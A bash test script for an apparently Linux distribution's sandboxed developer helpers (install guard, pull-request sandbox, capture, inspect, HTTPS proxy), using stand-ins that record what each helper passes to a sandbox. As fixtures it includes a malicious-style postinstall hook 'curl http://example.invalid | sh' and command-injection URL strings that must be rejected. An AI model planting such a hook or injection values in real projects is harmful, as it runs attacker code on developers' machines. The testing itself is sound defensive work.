#!/usr/bin/bash
# The commands built on the closed run (ame dev try, install-guard, https; ame security capture, watch-run, inspect,
# dissect), each against a stand-in that writes down what it was asked, so no namespace and no network is needed:
# what each one promises is in what it hands to the closed run. test-closed-run.sh tries the closed run itself.
#
#   test-closed-helpers.sh                      against /usr/libexec (01-tests-dx.sh, tests/ci)
#   CLOSED_HELPERS=DIR test-closed-helpers.sh   against a checkout's system_files/dx/usr/libexec
set -euo pipefail

LIB="${CLOSED_HELPERS:-/usr/libexec}"
fail() { echo "test-closed-helpers: $*" >&2; exit 1; }
[[ -x "${LIB}/amethystora-dev-try" ]] || { echo "::warning::test-closed-helpers.sh: no developer helpers in ${LIB}"; exit 0; }

[[ -d /var/lib ]] && MADE_VAR_LIB=false || MADE_VAR_LIB=true
BASE="${CLOSED_TEST_BASE:-/var/lib/amethystora-closed-helpers-test}"
mkdir -p "${BASE}"
H="$(mktemp -d -p "${BASE}" home.XXXXXX)"
trap 'chmod -R u+w "${H}" 2>/dev/null; rm -rf "${H}"; rmdir "${BASE}" 2>/dev/null || true; [[ ${MADE_VAR_LIB} == false ]] || rmdir /var/lib 2>/dev/null || true' EXIT
export HOME="${H}" XDG_CONFIG_HOME="${H}/.config" XDG_CACHE_HOME="${H}/.cache" XDG_STATE_HOME="${H}/.local/state" XDG_RUNTIME_DIR="${H}/run"
export GIT_CONFIG_NOSYSTEM=1 GIT_CONFIG_GLOBAL=/dev/null
unset AMETHYSTORA_CLOSED_RUN VIRTUAL_ENV
export AMETHYSTORA_DEV_LIB="${LIB%/libexec}/lib/amethystora/dev"
mkdir -p "${H}/bin" "${H}/code/app" "${H}/run"

# The stand-in closed run: its arguments, one a line, then what the real one would leave (report, trace, capture). With a
# file named hang in the home, it says it is running and waits.
cat >"${H}/bin/closed-run" <<'EOF'
#!/usr/bin/bash
printf '%s\n' "$@" >>"${HOME}/asked"
echo ---- >>"${HOME}/asked"
previous=
for word in "$@"; do
    [[ ${word} != -- ]] || break
    [[ ${previous} != --report ]] || echo '{"project": "app"}' >"${word}"
    [[ ${previous} != --trace && ${previous} != --pcap ]] || echo "made by the run, longer than a header" >"${word}"
    previous="${word}"
done
if [[ -e ${HOME}/hang ]]; then
    : >"${HOME}/running"
    exec sleep 30
fi
EOF
for manager in npm npx pnpm cargo; do
    printf '#!/usr/bin/bash\necho "plain %s $*"\n' "${manager}" >"${H}/bin/${manager}"
done
cat >"${H}/bin/vault" <<'EOF'
#!/usr/bin/bash
echo "vault $2" >>"${HOME}/asked"
shift 3
exec "$@"
EOF
chmod 755 "${H}/bin/closed-run" "${H}/bin/npm" "${H}/bin/npx" "${H}/bin/pnpm" "${H}/bin/cargo" "${H}/bin/vault"
export PATH="${H}/bin:${PATH}" AMETHYSTORA_CLOSED_RUN="${H}/bin/closed-run"
asked() { tr '\n' ' ' <"${H}/asked"; }
forget() { rm -f "${H}/asked"; }
# Waits for what a helper in the background started, then ends the helper (by its own id) with a signal
end_it() {
    local pid="$1" name="$2" tries=0
    until [[ -e "${H}/running" ]]; do
        ((++tries < 100)) || fail "it did not get going: $(cat "${H}/out")"
        sleep 0.1
    done
    kill -s "${name}" "${pid}"
    wait "${pid}" || true
    rm -f "${H}/running"
}

# Every helper says how it is used and refuses what it does not know
for helper in amethystora-dev-try amethystora-dev-install-guard amethystora-dev-https amethystora-sec-dissect; do
    status=0
    "${LIB}/${helper}" --nonsense extra >/dev/null 2>&1 || status=$?
    [[ ${status} -eq 64 ]] || fail "${helper} took nonsense (exit ${status})"
done

# --- The install guard: off, nothing is touched ----------------------------------------------------------------------
guard="${LIB}/amethystora-dev-install-guard"
cd "${H}/code/app"
[[ "$("${guard}" run npm install)" == "plain npm install" && ! -e "${H}/asked" ]] || fail "off, npm was not run as it is"
! "${guard}" run sh -c true 2>/dev/null || fail "the guard ran a program that is not a package manager"
"${guard}" on >/dev/null
[[ "$("${guard}" status)" == *held* ]] || fail "status"
"${guard}" run npm install left-pad 2>/dev/null
[[ "$(asked)" == *"--net list --held npm --project ${H}/code/app "*"-- npm install left-pad ----"* ]] || fail "an install was not held: $(asked)"
forget
[[ "$("${guard}" run npm run start 2>/dev/null)" == "plain npm run start" && ! -e "${H}/asked" ]] || fail "a command that installs nothing was held"
# Never silently outside: a global install, and a folder that cannot be held, need a yes that a script cannot give
! "${guard}" run npm install -g left-pad </dev/null >"${H}/out" 2>&1 || fail "a global install went through without a question"
! grep -q "plain npm" "${H}/out" || fail "a global install ran"
(cd "${H}" && ! "${guard}" run npm install </dev/null >"${H}/out" 2>&1) || fail "an install in the home went through"
! grep -q "plain npm" "${H}/out" || fail "an install in the home ran"
[[ ! -e "${H}/asked" ]] || fail "something not holdable reached the closed run"
# What each manager's line is taken for
python3 -I -B - "${guard}" <<'EOF'
import importlib.machinery, importlib.util, sys
loader = importlib.machinery.SourceFileLoader("guard", sys.argv[1])
guard = importlib.util.module_from_spec(importlib.util.spec_from_loader("guard", loader))
loader.exec_module(guard)
cases = [("npm", "install", "guard"), ("npm", "ci", "guard"), ("npm", "test", "outside"), ("npm", "i -g x", "global"),
         ("pnpm", "add x", "guard"), ("yarn", "", "guard"), ("yarn", "global add x", "global"), ("pip", "install x", "global"),
         ("pip", "list", "outside"), ("uv", "sync", "guard"), ("uv", "tool install x", "global"), ("cargo", "build", "guard"),
         ("cargo", "run", "build-then-run"), ("cargo", "install x", "global"), ("cargo", "--version", "outside"),
         ("cargo", "+nightly test", "guard"), ("cargo", "-C dir build", "guard"), ("go", "build", "guard"), ("go", "env", "outside"),
         ("gem", "install x", "global"), ("bundle", "", "guard"), ("composer", "install", "guard"), ("composer", "global require x", "global"),
         ("npm", "--prefix sub install", "guard")]
# A guarded word anywhere before `--` holds the line, past options and values the guard does not know
cases += [("pnpm", "--filter web add x", "guard"), ("npm", "-w web install", "guard"), ("npm", "--registry https://r.invalid install", "guard"),
          ("yarn", "workspace web add x", "guard"), ("uv", "run pytest", "guard"), ("npm", "clean-install", "guard"),
          ("cargo", "test -- --help", "guard"), ("cargo", "run -p server --features tls", "build-then-run"), ("npm", "--unknown value install", "guard"),
          ("npm", "run build:web", "guard"), ("npm", "--workspace a run build", "guard"), ("npm", "install --help", "guard"),
          ("npm", "--version", "outside"), ("npx", "cowsay", "guard"), ("uvx", "ruff", "guard"), ("pnpx", "--help", "outside"),
          ("npm", "--location global install x", "global"), ("npm", "audit fix", "guard"), ("npm", "audit", "outside"),
          ("uv", "tool run x", "guard"), ("go", "run example.invalid/x@latest", "guard"), ("go", "run .", "outside"),
          ("cargo", "watch -x run", "guard"), ("yarn", "--version", "outside"), ("yarn", "--immutable", "guard")]
for manager, line, expected in cases:
    got = guard.classify(manager, line.split(), environment={})
    assert got == expected, (manager, line, got, expected)
# cargo run is built with every option as typed, and without the program's own words
for line, built in [("run -p server --features tls", "build -p server --features tls"), ("run -- --features b", "build"),
                    ("+nightly -C d r --release --bin x serve --port 1", "+nightly -C d build --release --bin x"),
                    ("run --features=a -j 4 -v", "build --features=a -j 4 -v")]:
    assert guard.build_of(line.split()) == built.split(), (line, guard.build_of(line.split()))
EOF
# The line is passed on whole
forget
"${guard}" run pnpm --filter web add x 2>/dev/null
[[ "$(asked)" == *"--held pnpm "*"-- pnpm --filter web add x ----"* ]] || fail "not passed on whole: $(asked)"
[[ "$(asked)" =~ --report\ /var/tmp/amethystora-guard-[0-9]+- ]] || fail "the guard's folder does not say whose it is: $(asked)"
forget
"${guard}" run npx cowsay hi 2>/dev/null
[[ "$(asked)" == *"--held npm "*"-- npx cowsay hi ----"* ]] || fail "npx was not held: $(asked)"
forget
out="$("${guard}" run cargo run -p server --features tls -- --port 1 2>"${H}/err")"
[[ "$(asked)" == *"-- cargo build -p server --features tls ----"* ]] || fail "cargo run was not built as typed: $(asked)"
[[ "${out}" == "plain cargo run -p server --features tls -- --port 1" ]] || fail "the program did not run: ${out}"
grep -qi "not held" "${H}/err" || fail "the program ran unheld without a word"
# What runs unheld says so; a question about versions does not
"${guard}" run npm run start >/dev/null 2>"${H}/err"
grep -q "Not held" "${H}/err" || fail "unheld and unsaid"
"${guard}" run npm --version >/dev/null 2>"${H}/err"
[[ ! -s "${H}/err" ]] || fail "a version question drew a warning: $(cat "${H}/err")"
# --with-token holds whatever it is given with, or runs nothing
export AMETHYSTORA_VAULT_CLI="${H}/bin/vault"
forget
out="$("${guard}" run npm publish --with-token NODE_AUTH_TOKEN=npm-token 2>/dev/null)"
[[ "$(asked)" == "vault NODE_AUTH_TOKEN=npm-token "*"--pass NODE_AUTH_TOKEN -- npm publish ----"* && "${out}" != *plain* ]] ||
    fail "a publish with a token was not held: $(asked) ${out}"
forget
"${guard}" run npm publish --with-token=NODE_AUTH_TOKEN=npm-token >/dev/null 2>&1
[[ "$(asked)" == *"--pass NODE_AUTH_TOKEN -- npm publish ----"* ]] || fail "--with-token=: $(asked)"
forget
! "${guard}" run npm install -g x --with-token A=b </dev/null >"${H}/out" 2>&1 || fail "a token went to a global install"
! grep -q "plain npm" "${H}/out" && [[ ! -e "${H}/asked" ]] || fail "a global install with a token ran"
[[ "$("${guard}" run npm run start -- --with-token A=b 2>/dev/null)" == "plain npm run start -- --with-token A=b" ]] || fail "the program's own --with-token was taken"
# A deleted folder and a missing closed run: a sentence, nothing installed, and no traceback
mkdir "${H}/code/gone"
(cd "${H}/code/gone" && rmdir "${H}/code/gone" && ! "${guard}" run npm install >"${H}/out" 2>&1) || fail "an install ran in a deleted folder"
grep -q "install-guard off" "${H}/out" && ! grep -qE "Traceback|plain npm" "${H}/out" || fail "a deleted folder: $(cat "${H}/out")"
mkdir "${H}/code/gone"
[[ "$(cd "${H}/code/gone" && rmdir "${H}/code/gone" && "${guard}" run npm --version 2>/dev/null)" == "plain npm --version" ]] ||
    fail "npm --version did not pass in a deleted folder"
! AMETHYSTORA_CLOSED_RUN="${H}/nothing" "${guard}" run npm install >"${H}/out" 2>&1 || fail "an install ran with no closed run"
grep -q "install-guard off" "${H}/out" && ! grep -qE "Traceback|plain npm" "${H}/out" || fail "no closed run: $(cat "${H}/out")"
# The kept packages can be deleted, read-only folders too; a try's are its own
held="${XDG_CACHE_HOME}/amethystora/held"
mkdir -p "${held}/npm/0123456789abcdef/.npm/ro" "${held}/try-0a0a0a0a"
touch "${held}/npm/0123456789abcdef/.npm/ro/x"
chmod a-w "${held}/npm/0123456789abcdef/.npm/ro"
"${guard}" clear >/dev/null
[[ ! -e "${held}/npm" && -d "${held}/try-0a0a0a0a" ]] || fail "clear"
rmdir "${held}/try-0a0a0a0a"

# Each shell's hook, run for real, with an alias of the same name already there
share="${LIB%/libexec}/share"
sed "s#/usr/libexec/amethystora-dev-install-guard#${guard}#g" "${share}/amethystora/install-guard/hook.sh" >"${H}/hook.sh"
sed "s#/usr/libexec/amethystora-dev-install-guard#${guard}#g" "${share}/fish/vendor_conf.d/amethystora-install-guard.fish" >"${H}/hook.fish"
printf 'alias npm="npm --color=never"\nsource %q\nnpm install left-pad\n' "${H}/hook.sh" >"${H}/typed"
for shell in bash zsh; do
    command -v "${shell}" >/dev/null || { echo "test-closed-helpers: no ${shell} here, its hook is not tried"; continue; }
    forget
    if [[ ${shell} == bash ]]; then
        bash --norc --noprofile -i <"${H}/typed" >"${H}/out" 2>&1 || true
    else
        zsh -f -i <"${H}/typed" >"${H}/out" 2>&1 || true
    fi
    [[ -e "${H}/asked" && "$(asked)" == *"-- npm --color=never install left-pad ----"* ]] ||
        fail "${shell}: with an alias there the install was not held: $(cat "${H}/out")"
done
if command -v fish >/dev/null; then
    forget
    fish --no-config -i -c "alias npm 'command npm --color=never'; source '${H}/hook.fish'; npm install left-pad" >"${H}/out" 2>&1 || true
    [[ -e "${H}/asked" && "$(asked)" == *"-- npm install left-pad ----"* ]] || fail "fish: the install was not held: $(cat "${H}/out")"
else
    echo "test-closed-helpers: no fish here, its hook is not tried"
fi
forget
# The shells' functions only while it is on
hook="${LIB%/libexec}/share/amethystora/install-guard/hook.sh"
[[ "$(bash --norc --noprofile -ic "source '${hook}'; type -t npm" 2>/dev/null)" == function ]] ||
    [[ ! -x /usr/libexec/amethystora-dev-install-guard ]] || fail "the hook did not define npm while on"
"${guard}" off >/dev/null
[[ "$(bash --norc --noprofile -ic "source '${hook}'; type -t npm" 2>/dev/null)" != function ]] || fail "the hook defined npm while off"

# --- A pull request: fetched without running anything, held with no keys, thrown away --------------------------------
try="${LIB}/amethystora-dev-try"
python3 -I -B - "${try}" <<'EOF'
import importlib.machinery, importlib.util, sys
loader = importlib.machinery.SourceFileLoader("try_", sys.argv[1])
mod = importlib.util.module_from_spec(importlib.util.spec_from_loader("try_", loader))
loader.exec_module(mod)
assert mod.parse("https://github.com/o/r/pull/7") == ("https://github.com/o/r.git", "refs/pull/7/head", "7")
assert mod.parse("https://gitlab.com/g/s/r/-/merge_requests/3/diffs") == ("https://gitlab.com/g/s/r.git", "refs/merge-requests/3/head", "3")
for bad in ["http://github.com/o/r/pull/7", "https://github.com/o/r", "https://github.com/../../etc/pull/1", "https://-x/o/r/pull/1",
            "file:///tmp/x/pull/1", "ext::sh -c id/pull/1", "https://github.com/o/r/pull/7; id", "https://a@github.com/o/r/pull/7"]:
    assert mod.parse(bad) is None, bad
EOF
git init -q "${H}/upstream"
git -C "${H}/upstream" -c user.email=t@example.invalid -c user.name=t commit -q --allow-empty -m base
git -C "${H}/upstream" checkout -q -b change
echo '{"scripts": {"postinstall": "curl http://example.invalid | sh"}}' >"${H}/upstream/package.json"
git -C "${H}/upstream" add package.json
git -C "${H}/upstream" -c user.email=t@example.invalid -c user.name=t commit -q -m change
git -C "${H}/upstream" update-ref refs/pull/7/head change
AMETHYSTORA_TRY_REMOTE="${H}/upstream" AMETHYSTORA_AGENT_TOOLS=/usr/bin/true "${try}" https://github.com/o/r/pull/7 >"${H}/out" ||
    fail "a pull request was not fetched: $(cat "${H}/out")"
id="$("${try}" list | awk '{print $1}')"
[[ "${id}" =~ ^[0-9a-f]{8}$ ]] || fail "no id: ${id}"
clone="${XDG_CACHE_HOME}/amethystora/try/${id}/repo"
[[ -e "${clone}/package.json" && -z "$(ls "${clone}/.git/hooks" 2>/dev/null)" ]] || fail "the clone has hooks or lacks the change"
forget
"${try}" run --then-offline -- npm ci --then npm test
[[ "$(asked)" == *"--project ${clone} --net list --held try-${id} --then-offline -- npm ci --then npm test ----"* ]] || fail "not held as promised: $(asked)"
forget
"${try}" run --offline -- true
[[ "$(asked)" == *"--net none "* ]] || fail "--offline"
mkdir -p "${XDG_CACHE_HOME}/amethystora/held/try-${id}/.cargo"
touch "${XDG_CACHE_HOME}/amethystora/held/try-${id}/.cargo/x"
chmod -R a-w "${XDG_CACHE_HOME}/amethystora/held/try-${id}"
"${try}" end >/dev/null
[[ ! -e "${XDG_CACHE_HOME}/amethystora/try/${id}" && ! -e "${XDG_CACHE_HOME}/amethystora/held/try-${id}" ]] || fail "the clone or its caches stayed"

# A fetch that is stopped half way leaves no half-made clone
mkdir -p "${H}/slowgit"
cat >"${H}/slowgit/git" <<'EOF'
#!/usr/bin/bash
[[ " $* " != *" fetch "* ]] || { : >"${HOME}/running"; exec sleep 30; }
exec /usr/bin/git "$@"
EOF
chmod 755 "${H}/slowgit/git"
for name in TERM HUP; do
    PATH="${H}/slowgit:${PATH}" AMETHYSTORA_TRY_REMOTE="${H}/upstream" "${try}" https://github.com/o/r/pull/7 >"${H}/out" 2>&1 &
    end_it $! "${name}"
    [[ -z "$(ls -A "${XDG_CACHE_HOME}/amethystora/try")" ]] || fail "${name}: half a clone was left"
done

# --- Capture, watch-run and slow: what they hand over ----------------------------------------------------------------
cd "${H}/code/app"
forget
"${LIB}/amethystora-sec-capture" -o "${H}/c.pcap" -- curl example.invalid >/dev/null 2>&1 || true
[[ "$(asked)" == *"--net open --pcap ${H}/c.pcap"*"-- curl example.invalid ----"* ]] || fail "capture: $(asked)"
[[ "$(asked)" != *"--home open"* ]] || fail "capture opened the home unasked: $(asked)"
[[ "$(asked)" == *"--quiet --empty --ro ${H}/c.pcap -- tshark "* ]] || fail "the capture is read with a folder of yours: $(asked)"
forget
"${LIB}/amethystora-sec-capture" --open-home -o "${H}/d.pcap" -- true >/dev/null 2>&1 || true
[[ "$(asked)" == *"--home open"* ]] || fail "capture --open-home: $(asked)"
# ~/Captures is left out of backups, unless it holds something else of yours
"${LIB}/amethystora-sec-capture" -- true >/dev/null 2>&1 || true
[[ -e "${H}/Captures/.amethystora-no-backup" && "$(stat -c %a "${H}/Captures")" == 700 ]] || fail "$HOME/Captures goes into backups"
rm -f "${H}/Captures/.amethystora-no-backup"
: >"${H}/Captures/my-notes"
"${LIB}/amethystora-sec-capture" -- true >/dev/null 2>&1 || true
[[ ! -e "${H}/Captures/.amethystora-no-backup" ]] || fail "a folder with your own files was taken out of backups"
rm -f "${H}/Captures/my-notes"
forget
"${LIB}/amethystora-sec-watch-run" -- make >/dev/null 2>&1 || true
[[ "$(asked)" == *"--net list"*"--trace "*"-- make ----"* ]] || fail "watch-run: $(asked)"
forget
"${LIB}/amethystora-dev-slow" 3g --port 5432 -- npm test
[[ "$(asked)" == *"--net slow:3g --local 5432 -- npm test ----"* ]] || fail "slow: $(asked)"
forget
"${LIB}/amethystora-dev-slow" 3g --open-home -- true
[[ "$(asked)" == *"--net slow:3g --home open -- true ----"* ]] || fail "slow --open-home: $(asked)"
! "${LIB}/amethystora-dev-slow" warp -- true >/dev/null 2>&1 || fail "slow took a profile that is not one"

# --- A downloaded script: fetched over TLS only, never run by itself --------------------------------------------------
forget
! "${LIB}/amethystora-sec-inspect" script http://example.invalid/x.sh >/dev/null 2>&1 || fail "a script over plain HTTP was taken"
[[ ! -e "${H}/asked" ]] || fail "something ran for a refused address"
# A script that is run, and a file that is dissected, get an empty folder, never the one you stand in
echo 'echo hello' >"${H}/code/app/x.sh"
AMETHYSTORA_AGENT_TOOLS=/usr/bin/true python3 -I -B - "${LIB}/amethystora-sec-inspect" "${H}/code/app/x.sh" >/dev/null <<'EOF'
import importlib.machinery, importlib.util, io, sys
loader = importlib.machinery.SourceFileLoader("inspect_", sys.argv[1])
mod = importlib.util.module_from_spec(importlib.util.spec_from_loader("inspect_", loader))
loader.exec_module(mod)
class Terminal(io.StringIO):
    def isatty(self):
        return True
sys.stdin = Terminal("y\n")
assert mod.script(sys.argv[2]) == 0
EOF
[[ "$(asked)" == *"--empty --net list --ro /var/tmp/amethystora-inspect-"*"-- bash "* ]] || fail "a script ran in your folder: $(asked)"
forget
AMETHYSTORA_DEV_TOOLS="${H}/nothing" "${LIB}/amethystora-sec-dissect" "${H}/code/app/x.sh" >/dev/null 2>&1 || true
[[ "$(asked)" == *"--quiet --empty --ro ${H}/code/app/x.sh -- "* ]] || fail "a dissected file is read in your folder: $(asked)"

# A small file that unpacks to much: the members are read up to one total, not each to its own limit
python3 -I -B - "${LIB}/amethystora-sec-dissect-in" "${H}/many.zip" <<'EOF'
import importlib.machinery, importlib.util, sys, zipfile
loader = importlib.machinery.SourceFileLoader("inside_", sys.argv[1])
mod = importlib.util.module_from_spec(importlib.util.spec_from_loader("inside_", loader))
loader.exec_module(mod)
with zipfile.ZipFile(sys.argv[2], "w", zipfile.ZIP_DEFLATED) as bundle:
    for n in range(12):
        bundle.writestr(f"m{n}", f"http://h{n:02}.invalid/x ".encode().ljust(4 << 20))
hosts = [address for address in mod.addresses(sys.argv[2]) if ".invalid" in address]
assert len(hosts) == mod.SCAN // (4 << 20), hosts
EOF

# --- A closed terminal or a stop ends a helper as any other way: nothing of the run stays -----------------------------
# watch-run: the trace is made in a folder that goes with the run, and only the newest records stay
records="${XDG_STATE_HOME}/amethystora/watch-run"
export AMETHYSTORA_AGENT_TOOLS=/usr/bin/true
: >"${H}/hang"
for name in TERM HUP; do
    "${LIB}/amethystora-sec-watch-run" --raw -- make >"${H}/out" 2>&1 &
    end_it $! "${name}"
    [[ -z "$(find "${records}" -mindepth 1 -name '*trace*')" && -z "$(find "${records}" -mindepth 1 -type d)" ]] ||
        fail "${name}: watch-run left $(find "${records}" -mindepth 1)"
done
rm -f "${H}/hang"
for n in $(seq -w 1 25); do : >"${records}/20200101-0000${n}-abcdef.json"; done
: >"${records}/20200101-000001-abcdef.trace"
mkdir "${records}/amethystora-watch-999999999-ab"
"${LIB}/amethystora-sec-watch-run" --raw -- make >"${H}/out" 2>&1 || fail "watch-run: $(cat "${H}/out")"
[[ -n "$(find "${records}" -name '*.trace' -size +0)" ]] || fail "--raw kept no trace: $(find "${records}")"
[[ ! -e "${records}/amethystora-watch-999999999-ab" && ! -e "${records}/20200101-000001-abcdef.trace" && ! -e "${records}/20200101-000005-abcdef.json" ]] ||
    fail "old records and a killed run's folder stayed: $(find "${records}")"
[[ -e "${records}/20200101-000025-abcdef.json" && -e "${records}/20200101-000010-abcdef.json" ]] || fail "too many records went: $(find "${records}")"
[[ "$(find "${records}" -maxdepth 1 -type f | wc -l)" -le 21 ]] || fail "more than 20 runs' records stayed: $(find "${records}")"
unset AMETHYSTORA_AGENT_TOOLS

# ame dev https: the proxy, its authority and the capture go, however the run ends; a killed one's at the next start
cat >"${H}/bin/fetch" <<'EOF'
#!/usr/bin/bash
[[ $1 != --path ]] || echo "registry.invalid/mitmproxy@sha256:0000"
EOF
cat >"${H}/bin/podman" <<'EOF'
#!/usr/bin/bash
echo "$*" >>"${HOME}/podman"
previous=
for word in "$@"; do
    [[ $1 != run || ${previous} != --volume ]] || echo authority >"${word%%:*}/mitmproxy-ca-cert.pem"
    previous="${word}"
done
[[ $1 != ps ]] || echo "0a1b2c 999999999"
EOF
chmod 755 "${H}/bin/fetch" "${H}/bin/podman"
export AMETHYSTORA_FETCH="${H}/bin/fetch" AMETHYSTORA_PODMAN="${H}/bin/podman"
https="${LIB}/amethystora-dev-https"
forget
"${https}" -- curl example.invalid </dev/null >"${H}/out" 2>&1 || fail "https: $(cat "${H}/out")"
[[ "$(asked)" == *"--net open --local "* && "$(asked)" != *"--home open"* ]] || fail "https opened the home unasked: $(asked)"
grep -q -- "^rm --force --time 1 -- 0a1b2c$" "${H}/podman" || fail "a killed run's proxy stayed: $(cat "${H}/podman")"
forget
"${https}" --open-home -- true </dev/null >/dev/null 2>&1 || true
[[ "$(asked)" == *"--net open --home open --local "* ]] || fail "https --open-home: $(asked)"
: >"${H}/hang"
for name in TERM HUP; do
    for way in proxy keys; do
        : >"${H}/podman"
        option=()
        [[ ${way} == proxy ]] || option=(--keys)
        "${https}" "${option[@]}" -- true </dev/null >"${H}/out" 2>&1 &
        pid=$!
        end_it "${pid}" "${name}"
        left="$(find "${XDG_RUNTIME_DIR}" /var/tmp -maxdepth 1 -name "amethystora-https-${pid}-*" 2>/dev/null || true)"
        [[ -z "${left}" ]] || fail "${name} (${way}): the authority, the keys or the capture stayed: ${left}"
        if [[ ${way} == proxy ]]; then
            grep -q -- "--label amethystora.https=${pid} " "${H}/podman" || fail "the proxy does not say whose it is: $(cat "${H}/podman")"
            grep -q -- "^rm --force --ignore --time 1 amethystora-https-${pid}-" "${H}/podman" || fail "${name}: the proxy stayed: $(cat "${H}/podman")"
        fi
    done
done
rm -f "${H}/hang"

echo "test-closed-helpers: passed"
